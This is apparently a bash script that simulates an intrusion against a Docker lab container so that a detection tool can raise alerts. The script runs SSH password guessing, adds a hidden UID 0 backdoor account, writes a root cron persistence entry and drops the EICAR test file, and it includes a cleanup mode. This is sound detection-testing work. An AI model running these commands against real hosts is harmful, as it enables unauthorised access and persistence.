#!/usr/bin/env bash
# Safe attack simulation against the LAB endpoint only (container aegis-lab-web01).
# Scenario: SSH password guessing that succeeds, a UID 0 backdoor account, cron persistence,
# and a dropped EICAR test file. Run `lab/simulate.sh cleanup` to undo.
set -euo pipefail
TARGET=aegis-lab-web01
NET=single-node_default
docker inspect "$TARGET" >/dev/null 2>&1 || { echo "lab endpoint $TARGET is not running (deploy/setup-lab.sh)"; exit 1; }

if [[ "${1:-}" == "cleanup" ]]; then
  docker exec "$TARGET" bash -c 'userdel -f sysupdate 2>/dev/null; rm -f /etc/cron.d/sysupdate /tmp/.cache/update.sh; true'
  echo "cleaned up"; exit 0
fi

echo "[1/4] SSH password guessing from an attacker container, then a successful login (T1110, T1078)"
docker run --rm --network "$NET" alpine:3 sh -c '
  apk add -q openssh-client sshpass >/dev/null
  for u in admin oracle test ubuntu postgres git deploy; do
    sshpass -p "Password1" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=3 "$u@web-01" true 2>/dev/null || true
  done
  sshpass -p "Winter2026!" ssh -o StrictHostKeyChecking=no deploy@web-01 "id; uname -a"' || true

echo "[2/4] Backdoor account with UID 0 (T1136.001)"
docker exec "$TARGET" useradd -o -u 0 -g 0 -M -d /var/tmp/.s -s /bin/bash sysupdate || true

echo "[3/4] Cron persistence (T1053.003)"
docker exec "$TARGET" bash -c 'echo "*/5 * * * * root /tmp/.cache/update.sh >/dev/null 2>&1" > /etc/cron.d/sysupdate'

echo "[4/4] Drop the EICAR antivirus test file as a 'payload' (T1105)"
docker exec "$TARGET" bash -c 'mkdir -p /tmp/.cache && printf "%s" "X5O!P%@AP[4\PZX54(P^)7CC)7}\$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!\$H+H*" > /tmp/.cache/update.sh'

echo "Done. Alerts reach Aegis on its next poll. Watch the console or run: aegis cases"
